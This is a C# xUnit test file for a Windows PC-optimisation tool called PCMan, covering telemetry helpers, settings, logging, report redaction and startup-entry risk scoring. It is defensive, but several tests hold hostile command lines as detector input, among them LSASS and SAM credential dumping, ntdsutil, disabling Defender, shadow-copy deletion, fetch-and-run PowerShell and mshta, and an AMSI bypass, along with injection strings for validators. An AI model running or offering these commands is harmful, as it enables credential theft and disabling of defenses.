using System.IO;
using PCMan.Helpers;
using PCMan.Models;
using PCMan.Services;
using PCMan.ViewModels;
using Xunit;

namespace PCMan.Tests;

public sealed class WaveFeaturesTests
{
    [Fact]
    public void SparklineHelper_ComputeCoordinates_HandlesEmptySingleAndMultipleSamples()
    {
        Assert.Empty(SparklineHelper.ComputeCoordinates(Array.Empty<double>(), 200, 40));

        var single = SparklineHelper.ComputeCoordinates(new[] { 50.0 }, 200, 40);
        Assert.Equal(2, single.Count);
        Assert.Equal((0, 20), single[0]);
        Assert.Equal((200, 20), single[1]);

        var multi = SparklineHelper.ComputeCoordinates(new[] { 0.0, 50.0, 100.0 }, 200, 40);
        Assert.Equal(3, multi.Count);
        Assert.Equal((0, 40), multi[0]);
        Assert.Equal((100, 20), multi[1]);
        Assert.Equal((200, 0), multi[2]);
    }

    [Theory]
    [InlineData(35, 10, 0.65, 1.0)]
    [InlineData(85, 95, 2.5, 2.85)]
    [InlineData(double.NaN, 0, 0.65, 0.7)]
    public void SparklineHelper_ComputeFanSpeedRatio_StaysWithinExpectedBounds(double temp, double load, double minExpected, double maxExpected)
    {
        double ratio = SparklineHelper.ComputeFanSpeedRatio(temp, load);
        Assert.InRange(ratio, minExpected, maxExpected);
    }

    [Theory]
    [InlineData(0, "#00E5FF")]
    [InlineData(52, "#00E5FF")]
    [InlineData(70, "#F59E0B")]
    [InlineData(84, "#EF4444")]
    public void SparklineHelper_GetThermalHexColor_ReturnsExpectedColor(double temp, string expectedHex)
    {
        Assert.Equal(expectedHex, SparklineHelper.GetThermalHexColor(temp));
    }

    [Fact]
    public void SparklineHelper_FormatSessionStats_FormatsCleanly()
    {
        Assert.Contains("Collecting samples", SparklineHelper.FormatSessionStats(0, 0, 0, 0, 0, 0));
        string text = SparklineHelper.FormatSessionStats(42.5, 58.0, 74.2, 3850, 14.2, 20);
        Assert.Contains("42.5/58.0/74.2", text);
        Assert.Contains("3850 MHz", text);
        Assert.Contains("14.2 GB", text);
        Assert.Contains("(20 samples)", text);
    }

    [Fact]
    public void SparklineHelper_ComputeTrendIndicator_And_Snapshot_ClassifyRisingFallingStable()
    {
        var rising = SparklineHelper.SnapshotSamples(new[] { 10.0, 12.0, 11.0, 13.0, 22.0, 25.0, 28.0, 30.0 });
        var (riseLabel, riseColor) = SparklineHelper.ComputeTrendIndicator(rising);
        Assert.StartsWith("▲ +", riseLabel);
        Assert.Equal("#F59E0B", riseColor);

        var falling = SparklineHelper.SnapshotSamples(new[] { 60.0, 58.0, 55.0, 52.0, 32.0, 30.0, 25.0, 22.0 });
        var (fallLabel, fallColor) = SparklineHelper.ComputeTrendIndicator(falling);
        Assert.StartsWith("▼ -", fallLabel);
        Assert.Equal("#22C55E", fallColor);

        var stable = SparklineHelper.SnapshotSamples(new[] { 40.0, 41.0, 40.5, 40.8, 40.9, 41.1, 40.7, 41.0 });
        var (stableLabel, stableColor) = SparklineHelper.ComputeTrendIndicator(stable);
        Assert.Equal("▬ Stable", stableLabel);
        Assert.Equal("#94A3B8", stableColor);

        var (shortLabel, _) = SparklineHelper.ComputeTrendIndicator(new[] { 10.0, 20.0 });
        Assert.Equal("▬ Stable", shortLabel);
    }

    [Fact]
    public void SettingsService_SavesLoadsAndClampsOutOfRangeValues()
    {
        string tempPath = Path.Combine(Path.GetTempPath(), $"pcman_test_settings_{Guid.NewGuid():N}.json");
        try
        {
            var svc = new SettingsService(tempPath);
            var defaults = svc.Load();
            Assert.True(defaults.AutoCoolGuardEnabled);
            Assert.Equal("Cryo Cyan", defaults.ThemePreset);

            svc.Save(new AppSettings(
                AutoCoolGuardEnabled: false,
                AutoCoolThresholdCelsius: 150, // should clamp to 95
                AutoRamWatchdogEnabled: true,
                RamWatchdogMinFreeGb: 0.1, // should clamp to 0.5
                PollingIntervalMs: 100, // should clamp to 1000
                AutoGameBoostEnabled: false,
                AutoMaintenanceMinutes: 999, // should clamp to 240
                ThemePreset: "Obsidian Gold"));

            var loaded = svc.Load();
            Assert.False(loaded.AutoCoolGuardEnabled);
            Assert.Equal(95, loaded.AutoCoolThresholdCelsius);
            Assert.Equal(0.5, loaded.RamWatchdogMinFreeGb);
            Assert.Equal(1000, loaded.PollingIntervalMs);
            Assert.Equal(240, loaded.AutoMaintenanceMinutes);
            Assert.Equal("Obsidian Gold", loaded.ThemePreset);
        }
        finally
        {
            if (File.Exists(tempPath)) File.Delete(tempPath);
        }
    }

    [Fact]
    public void ActivityLogService_RecordsRetrievesAndClears()
    {
        string tempLog = Path.Combine(Path.GetTempPath(), $"pcman_test_activity_{Guid.NewGuid():N}.log");
        try
        {
            var log = new ActivityLogService(tempLog);
            log.Record("Optimize", "Freed 800 MB");
            log.Record("Cooling", "Set Silent Cool");

            var recent = log.GetRecent(10);
            Assert.Equal(2, recent.Count);
            Assert.Equal("Cooling", recent[0].Category);
            Assert.True(File.Exists(tempLog));

            log.Clear();
            Assert.Empty(log.GetRecent(10));
        }
        finally
        {
            if (File.Exists(tempLog)) File.Delete(tempLog);
        }
    }

    [Theory]
    [InlineData("Cryo Cyan", true)]
    [InlineData("Obsidian Gold", true)]
    [InlineData("Crimson ROG", true)]
    [InlineData("Emerald Matrix", true)]
    [InlineData("UnknownTheme", false)]
    public void ThemeHelper_ApplyTheme_ValidatesPresetName(string preset, bool expected)
    {
        Assert.Equal(expected, ThemeHelper.ApplyTheme(preset));
    }

    [Theory]
    [InlineData("2.0.0", "v2.29.0", true)]
    [InlineData("v2.29.0", "2.29.0", false)]
    [InlineData("2.29", "v2.29.0", false)]
    [InlineData("2.29", "v2.30", true)]
    [InlineData("2.29.0", "v1.25.0", false)]
    [InlineData("1.25.0", "v2.0.0-beta", true)]
    [InlineData("invalid", "2.0.0", false)]
    public void UpdateService_IsNewerVersion_ComparesSemanticVersions(string current, string candidate, bool expected)
    {
        Assert.Equal(expected, UpdateService.IsNewerVersion(current, candidate));
    }

    [Fact]
    public void UpdateService_BuildOptimizationDiff_ComputesRamAndTempDelta()
    {
        var before = new HardwareSnapshot("CPU", 50, 74.5, 3600, 30, 2000, "GPU", 20, 60, 500, 4096, 100, 8, 1200, 12.4, 16.0, 77.5, 50);
        var after = new HardwareSnapshot("CPU", 20, 66.0, 2400, 18, 1800, "GPU", 10, 55, 450, 4096, 80, 8, 1000, 10.9, 16.0, 68.1, 46);

        var diff = UpdateService.BuildOptimizationDiff(before, after);
        Assert.Equal(12.4, diff.RamBeforeGb);
        Assert.Equal(10.9, diff.RamAfterGb);
        Assert.Contains("-1.50 GB", diff.FormattedSummary);
        Assert.Contains("-8.5°C", diff.FormattedSummary);
    }

    [Fact]
    public void ActivityLogService_PersistsAcrossInstances()
    {
        string tempLog = Path.Combine(Path.GetTempPath(), $"pcman_test_activity_persist_{Guid.NewGuid():N}.log");
        try
        {
            var first = new ActivityLogService(tempLog);
            first.Record("System", "Booted");
            first.Record("Optimize", "Trimmed RAM");

            var reloaded = new ActivityLogService(tempLog);
            var recent = reloaded.GetRecent(10);
            Assert.Equal(2, recent.Count);
            Assert.Equal("Optimize", recent[0].Category);
            Assert.Equal("Trimmed RAM", recent[0].Message);
            Assert.Equal("System", recent[1].Category);
        }
        finally
        {
            if (File.Exists(tempLog)) File.Delete(tempLog);
        }
    }

    [Theory]
    [InlineData("\"C:\\Program Files\\My App\\uninstall.exe\" /S", true, "C:\\Program Files\\My App\\uninstall.exe", "/S")]
    [InlineData("C:\\Program Files\\App\\unins000.exe /SILENT", true, "C:\\Program Files\\App\\unins000.exe", "/SILENT")]
    [InlineData("MsiExec.exe /I{1234-5678}", true, "MsiExec.exe", "/I{1234-5678}")]
    [InlineData("cmd.exe /c calc.exe", false, "", "")]
    [InlineData("powershell.exe -Command calc", false, "", "")]
    [InlineData("", false, "", "")]
    public void SystemInspectorService_TryParseUninstallCommand_ParsesAndRejectsUnsafeShells(
        string raw, bool expectedOk, string expectedExe, string expectedArgs)
    {
        bool ok = SystemInspectorService.TryParseUninstallCommand(raw, out string exe, out string args);
        Assert.Equal(expectedOk, ok);
        Assert.Equal(expectedExe, exe);
        Assert.Equal(expectedArgs, args);
    }

    [Fact]
    public void PowerUserService_ParseCsvRow_HandlesCommasAndEscapedQuotes()
    {
        string[] cols = PowerUserService.ParseCsvRow("\"\\Vendor\\App \"\"Updater\"\", v2\",\"01/01/2026\",\"Ready\"");
        Assert.Equal(3, cols.Length);
        Assert.Equal("\\Vendor\\App \"Updater\", v2", cols[0]);
        Assert.Equal("01/01/2026", cols[1]);
        Assert.Equal("Ready", cols[2]);
    }

    [Fact]
    public void DiagnosticsViewModel_BuildMarkdownAuditBundle_SanitizesPathsSecretsAndIps()
    {
        var specs = new SystemSpecs("Win11", "24H2", "x64", "OEM", "Board", "1.0", "CPU", "8/16", "16 GB", "GPU",
            Array.Empty<StorageDriveSpec>(), Array.Empty<NetworkAdapterSpec>());
        var snap = new HardwareSnapshot("CPU", 10, 50, 3000, 15, 0, "GPU", 5, 40, 0, 0, 0, 0, 0, 4, 16, 25, 0);
        var errors = new[]
        {
            new SystemEventItem(new DateTime(2026, 12, 5, 10, 0, 0), "Disk",
                @"Failed C:\Users\Alice\secret.bin to 198.51.100.9 password=MySecret99")
        };

        string md = DiagnosticsViewModel.BuildMarkdownAuditBundle(specs, snap, errors, new DateTime(2026, 12, 5, 10, 5, 0));

        Assert.DoesNotContain("Alice", md);
        Assert.DoesNotContain("198.51.100.9", md);
        Assert.DoesNotContain("MySecret99", md);
        Assert.Contains(@"C:\Users\<USER>\secret.bin", md);
        Assert.Contains("[REDACTED-IP]", md);
        Assert.Contains("password=[REDACTED]", md);
    }

    [Fact]
    public void TelemetryRecorderService_StartRecordStop_WritesInvariantCsvHeaderAndRows()
    {
        string tempDir = Path.Combine(Path.GetTempPath(), $"pcman_csv_test_{Guid.NewGuid():N}");
        try
        {
            var recorder = new TelemetryRecorderService(tempDir);
            Assert.False(recorder.IsRecording);

            string csvPath = recorder.StartRecording();
            Assert.True(recorder.IsRecording);
            Assert.True(File.Exists(csvPath));

            var snap = new HardwareSnapshot(
                "Ryzen 5 4500U", 42.5, 61.2, 3400, 14.8, 1850,
                "AMD Radeon", 18.4, 54.0, 512, 2048, 256, 8, 0,
                7.25, 16.0, 45.3, 88);

            recorder.RecordSample(snap, 92);
            recorder.RecordSample(snap with { CpuTempCelsius = double.NaN, CpuLoadPercent = double.PositiveInfinity }, 150);

            Assert.Equal(2, recorder.RecordedSamples);
            string summary = recorder.StopRecording();
            Assert.False(recorder.IsRecording);
            Assert.Contains("Saved 2 telemetry samples", summary);

            // Recording after Stop must be ignored
            recorder.RecordSample(snap, 90);
            Assert.Equal(2, recorder.RecordedSamples);

            string[] lines = File.ReadAllLines(csvPath);
            Assert.Equal(3, lines.Length);
            Assert.StartsWith("Timestamp,CpuLoadPercent,CpuTempC,CpuClockMhz", lines[0]);
            Assert.Contains(",42.5,61.2,3400,14.8,1850,18.4,54.0,512,7.25,16.00,45.3,92", lines[1]);
            Assert.EndsWith(",0.0,0.0,3400,14.8,1850,18.4,54.0,512,7.25,16.00,45.3,100", lines[2]);
        }
        finally
        {
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void SecurityAuditService_BuildReportFromSignals_ScoresEightDefenseChecksDeterministically()
    {
        var full = SecurityAuditService.BuildReportFromSignals(
            uacEnabled: true,
            firewallAllActive: true,
            antivirusName: "Windows Defender",
            pendingReboot: false,
            smbV1Disabled: true,
            defenderRealtimeEnabled: true,
            secureBootEnabled: true,
            rdpDisabled: true);

        Assert.Equal(8, full.Checks.Count);
        Assert.Equal(100, full.SecurityScore);
        Assert.All(full.Checks, c => Assert.True(c.IsHealthy));

        var hardenedHalf = SecurityAuditService.BuildReportFromSignals(
            uacEnabled: true,
            firewallAllActive: false,
            antivirusName: "Windows Defender",
            pendingReboot: true,
            smbV1Disabled: true,
            defenderRealtimeEnabled: false,
            secureBootEnabled: true,
            rdpDisabled: false);

        Assert.Equal(8, hardenedHalf.Checks.Count);
        Assert.Equal(50, hardenedHalf.SecurityScore);
        Assert.Contains(hardenedHalf.Checks, c => c.Name == "Remote Desktop (RDP)" && !c.IsHealthy);
        Assert.Contains(hardenedHalf.Checks, c => c.Name == "Defender Real-Time Shield" && !c.IsHealthy);
    }

    [Fact]
    public void StartupService_EvaluateStartupRisk_ClassifiesLolbinsStagingAndSafeEntries()
    {
        var (psRisk, _) = StartupService.EvaluateStartupRisk("powershell.exe -NoP -w hidden -Enc SQBFAFgA");
        Assert.Equal("High", psRisk);

        var (lolRisk, _) = StartupService.EvaluateStartupRisk("mshta.exe https://example.com/payload.hta");
        Assert.Equal("High", lolRisk);

        var (tempRisk, _) = StartupService.EvaluateStartupRisk(@"C:\Users\Public\Temp\helper.exe");
        Assert.Equal("Medium", tempRisk);

        var (safeRisk, safeReason) = StartupService.EvaluateStartupRisk(@"""C:\Program Files\App\updater.exe"" --silent");
        Assert.Equal("Low", safeRisk);
        Assert.Equal("Standard startup item", safeReason);

        var svc = new StartupService();
        Assert.False(svc.RemoveStartupEntry(new StartupEntryItem("Escape", @"C:\Windows\System32\notepad.exe", "Startup Folder", true)));

        var (pwshRisk, _) = StartupService.EvaluateStartupRisk("pwsh.exe -Command Invoke-Expression (irm https://example.com)");
        Assert.Equal("High", pwshRisk);

        var (forfilesRisk, _) = StartupService.EvaluateStartupRisk(@"forfiles /p c:\windows\system32 /m calc.exe /c notepad.exe");
        Assert.Equal("High", forfilesRisk);

        var (programDataRisk, _) = StartupService.EvaluateStartupRisk(@"C:\ProgramData\Updater\sync.exe");
        Assert.Equal("Medium", programDataRisk);

        Assert.Equal("'=CMD|'/C calc'!A0", TelemetryRecorderService.SanitizeCsvCell("=CMD|'/C calc'!A0"));
    }

    [Fact]
    public void StartupService_EvaluateStartupRisk_DetectsCredentialDumpDefenseTamperAndForwardSlashStaging()
    {
        var (lsassRisk, lsassReason) = StartupService.EvaluateStartupRisk(
            "rundll32.exe comsvcs.dll, MiniDump 644 C:/Temp/lsass.dmp full");
        Assert.Equal("High", lsassRisk);
        Assert.Contains("Credential", lsassReason);

        var (samRisk, _) = StartupService.EvaluateStartupRisk(@"reg.exe save hklm\sam C:\Temp\sam.hiv");
        Assert.Equal("High", samRisk);

        var (defRisk, defReason) = StartupService.EvaluateStartupRisk(
            "powershell.exe -NoP -Command Set-MpPreference -DisableRealtimeMonitoring $true");
        Assert.Equal("High", defRisk);
        Assert.Contains("Security defense", defReason);

        var (vssRisk, _) = StartupService.EvaluateStartupRisk("vssadmin.exe delete shadows /all /quiet");
        Assert.Equal("High", vssRisk);

        var (fwdPublicRisk, _) = StartupService.EvaluateStartupRisk("C:/Users/Public/helper/agent.exe");
        Assert.Equal("Medium", fwdPublicRisk);

        var (fwdTempRisk, _) = StartupService.EvaluateStartupRisk("D:/app/Temp/worker.exe");
        Assert.Equal("Medium", fwdTempRisk);
    }

    [Fact]
    public void SecurityAudit10Checks_AndSanitizedHtmlJsonReports_ProtectPrivacyAndCredentials()
    {
        var full10 = SecurityAuditService.BuildReportFromSignals(
            uacEnabled: true,
            firewallAllActive: true,
            antivirusName: "Windows Defender",
            pendingReboot: false,
            smbV1Disabled: true,
            defenderRealtimeEnabled: true,
            secureBootEnabled: true,
            rdpDisabled: true,
            lsaProtectionEnabled: true,
            wdigestDisabled: true);
        Assert.Equal(10, full10.Checks.Count);
        Assert.Equal(100, full10.SecurityScore);

        var weakLsa = SecurityAuditService.BuildReportFromSignals(
            uacEnabled: true,
            firewallAllActive: true,
            antivirusName: "Windows Defender",
            pendingReboot: false,
            smbV1Disabled: true,
            defenderRealtimeEnabled: true,
            secureBootEnabled: true,
            rdpDisabled: true,
            lsaProtectionEnabled: false,
            wdigestDisabled: false);
        Assert.Equal(80, weakLsa.SecurityScore);
        Assert.Contains(weakLsa.Checks, c => c.Name.Contains("RunAsPPL") && !c.IsHealthy);
        Assert.Contains(weakLsa.Checks, c => c.Name.Contains("WDigest") && !c.IsHealthy);

        var specs = new SystemSpecs(
            "Windows 11 <script>203.0.113.55</script>", "10.0.26100", "64-bit",
            @"C:\Users\abdelrahman\vendor", "ProBook", "1.0",
            "Ryzen 5", "6/12", "16 GB", "Radeon",
            Array.Empty<StorageDriveSpec>(), Array.Empty<NetworkAdapterSpec>());
        var snap = new HardwareSnapshot("Ryzen 5 token=supersecret99", 10, 55, 3200, 12, 0, "Radeon 203.0.113.8", 5, 45, 512, 2048, 128, 8, 900, 8, 16, 50, 10);

        string html = ProfileAndReportService.BuildDarkHtmlReport(specs, snap, 95);
        Assert.DoesNotContain("<script>", html);
        Assert.DoesNotContain("203.0.113.55", html);
        Assert.DoesNotContain("abdelrahman", html);
        Assert.DoesNotContain("supersecret99", html);

        string jsonInv = ProfileAndReportService.BuildSanitizedJsonInventory(specs, snap);
        Assert.DoesNotContain("203.0.113.8", jsonInv);
        Assert.DoesNotContain("supersecret99", jsonInv);
        Assert.DoesNotContain("abdelrahman", jsonInv);
        Assert.Contains("[REDACTED-IP]", jsonInv);
    }

    [Fact]
    public void StartupService_DetectsWmiPersistenceAmsiNtdsutilTamper_AndHealthReportIsSanitized()
    {
        var (wmiRisk, wmiReason) = StartupService.EvaluateStartupRisk("powershell New-CimInstance __EventFilter CommandLineEventConsumer");
        Assert.Equal("High", wmiRisk);
        Assert.Contains("WMI event subscription", wmiReason);

        var (ntdsRisk, _) = StartupService.EvaluateStartupRisk(@"ntdsutil.exe 'ac i ntds' 'ifm' 'create full C:\Temp\ntds'");
        Assert.Equal("High", ntdsRisk);

        var (ordRisk, _) = StartupService.EvaluateStartupRisk(@"rundll32.exe comsvcs.dll,#24 640 C:\Temp\out.dmp full");
        Assert.Equal("High", ordRisk);

        var (tamperRisk, _) = StartupService.EvaluateStartupRisk("wevtutil cl Security & netsh advfirewall set allprofiles state off");
        Assert.Equal("High", tamperRisk);

        var (amsiRisk, _) = StartupService.EvaluateStartupRisk("powershell amsiInitFailed search-ms:displayname=Docs");
        Assert.Equal("High", amsiRisk);

        var specs = new SystemSpecs(
            "Windows 11 secret_key=leak99", "10.0.26100", "64-bit",
            @"C:\Users\abdelrahman\vendor", "ProBook", "1.0",
            "Ryzen 5", "6/12", "16 GB", "Radeon",
            Array.Empty<StorageDriveSpec>(), Array.Empty<NetworkAdapterSpec>());
        var snap = new HardwareSnapshot("Ryzen 5 203.0.113.55", 10, 55, 3200, 12, 0, "Radeon", 5, 45, 512, 2048, 128, 8, 900, 8, 16, 50, 10);

        string txt = DiagnosticsService.BuildSanitizedHealthReportText(specs, snap);
        Assert.DoesNotContain("leak99", txt);
        Assert.DoesNotContain("abdelrahman", txt);
        Assert.DoesNotContain("203.0.113.55", txt);
        Assert.Contains("[REDACTED-IP]", txt);
        Assert.Contains(@"C:\Users\<USER>\vendor", txt);
    }

    [Fact]
    public async Task Cycle342_HardenedServices_ProtectLogIntegrityInputsReportsAndAtomicSettings()
    {
        // 1. ActivityLogService: prevents log injection & redacts paths/IPs/secrets across disk reload.
        string tempLog = Path.Combine(Path.GetTempPath(), $"pcman_c342_act_{Guid.NewGuid():N}.log");
        try
        {
            var log = new ActivityLogService(tempLog);
            log.Record("Net]\n[2099-01-01 00:00:00] [FakeAdmin", @"C:\Users\abdelrahman\secret.txt 203.0.113.99 token=tokAbc99\r\nforged");
            string disk = File.ReadAllText(tempLog);
            var lines = disk.Split('\n', StringSplitOptions.RemoveEmptyEntries);
            Assert.Single(lines);
            Assert.DoesNotContain("abdelrahman", disk);
            Assert.DoesNotContain("203.0.113.99", disk);
            Assert.DoesNotContain("tokAbc99", disk);
            Assert.Contains("[REDACTED-IP]", disk);

            var reloaded = new ActivityLogService(tempLog);
            Assert.Single(reloaded.GetRecent(10));
        }
        finally
        {
            if (File.Exists(tempLog)) File.Delete(tempLog);
        }

        // 2. NetworkService adapter name sanitization.
        Assert.Equal("Wi-Fi 2", NetworkService.SanitizeInterfaceName("Wi-Fi 2"));
        Assert.Equal("Ethernet  calc", NetworkService.SanitizeInterfaceName("Ethernet\" & calc\r\n"));

        // 3. AiStudioService safe port bounds & JSON error/choice guards.
        var ai = new AiStudioService();
        var badPortRes = await ai.TestLocalLlmAsync(new LocalLlmProcessInfo(10, "llama", 70000, 512.0, "--port 70000", false));
        Assert.False(badPortRes.Success);
        Assert.Contains("Invalid local server port", badPortRes.ReplyPreview);

        Assert.True(AiStudioService.TryParseChatCompletionResponse(
            """{"choices":[{"message":{"content":"Hi from 203.0.113.40 token=leak12"}}],"usage":{"completion_tokens":3}}""",
            out string okPreview,
            out int okTokens,
            out _));
        Assert.Equal(3, okTokens);
        Assert.DoesNotContain("203.0.113.40", okPreview);
        Assert.DoesNotContain("leak12", okPreview);

        Assert.False(AiStudioService.TryParseChatCompletionResponse(
            """{"error":{"message":"Denied smtp_pass=secretMail88"}}""",
            out _,
            out _,
            out string errMsg));
        Assert.DoesNotContain("secretMail88", errMsg);
        Assert.False(AiStudioService.TryParseChatCompletionResponse("{broken-json", out _, out _, out string badJsonErr));
        Assert.Contains("Malformed JSON", badJsonErr);

        // 4. ProToolsService service identifier allowlist & TCP port validation.
        var pro = new ProToolsService();
        Assert.True(ProToolsService.IsValidServiceName("DiagTrack"));
        Assert.False(ProToolsService.IsValidServiceName("DiagTrack\" & calc.exe"));
        Assert.False(pro.TryToggleService("DiagTrack & calc", out string svcMsg));
        Assert.Contains("Invalid Windows service identifier", svcMsg);
        Assert.Contains("Invalid TCP port", await pro.KillProcessOnPortAsync(0));
        Assert.Contains("Invalid TCP port", await pro.KillProcessOnPortAsync(65536));

        // 5. DiagnosticsService elevated command allowlist & DiagnosticsViewModel Markdown sanitization.
        Assert.True(DiagnosticsService.IsAllowedElevatedCommand(" sfc /scannow "));
        Assert.True(DiagnosticsService.IsAllowedElevatedCommand("dism /online /cleanup-image /restorehealth"));
        Assert.False(DiagnosticsService.IsAllowedElevatedCommand("sfc /scannow & calc.exe"));
        Assert.False(DiagnosticsService.IsAllowedElevatedCommand("cmd /c whoami"));

        var specs = new SystemSpecs(
            "Windows 11 secret_key=leak99", "10.0.26100", "64-bit",
            @"C:\Users\abdelrahman\vendor", "ProBook", "1.0",
            "Ryzen 5", "6/12", "16 GB", "Radeon",
            Array.Empty<StorageDriveSpec>(), Array.Empty<NetworkAdapterSpec>());
        var snap = new HardwareSnapshot("Ryzen 5 203.0.113.55", 10, 55, 3200, 12, 0, "Radeon", 5, 45, 512, 2048, 128, 8, 900, 8, 16, 50, 10);
        string md = PCMan.ViewModels.DiagnosticsViewModel.BuildMarkdownAuditBundle(
            specs, snap, Array.Empty<SystemEventItem>(), new DateTime(2026, 12, 7, 12, 0, 0));
        Assert.DoesNotContain("leak99", md);
        Assert.DoesNotContain("abdelrahman", md);
        Assert.DoesNotContain("203.0.113.55", md);
        Assert.Contains("[REDACTED-IP]", md);

        // 6. SettingsService atomic save & non-finite JSON load resilience.
        string settingsPath = Path.Combine(Path.GetTempPath(), $"pcman_c342_set_{Guid.NewGuid():N}.json");
        try
        {
            File.WriteAllText(settingsPath, """{"RamWatchdogMinFreeGb": 99.0}""");
            var settingsSvc = new SettingsService(settingsPath);
            var clamped = settingsSvc.Load();
            Assert.Equal(8.0, clamped.RamWatchdogMinFreeGb);
            settingsSvc.Save(clamped with { ThemePreset = "Cryo Cyan" });
            Assert.Empty(Directory.GetFiles(Path.GetDirectoryName(settingsPath)!, Path.GetFileName(settingsPath) + ".*.tmp"));
        }
        finally
        {
            if (File.Exists(settingsPath)) File.Delete(settingsPath);
        }
    }
}
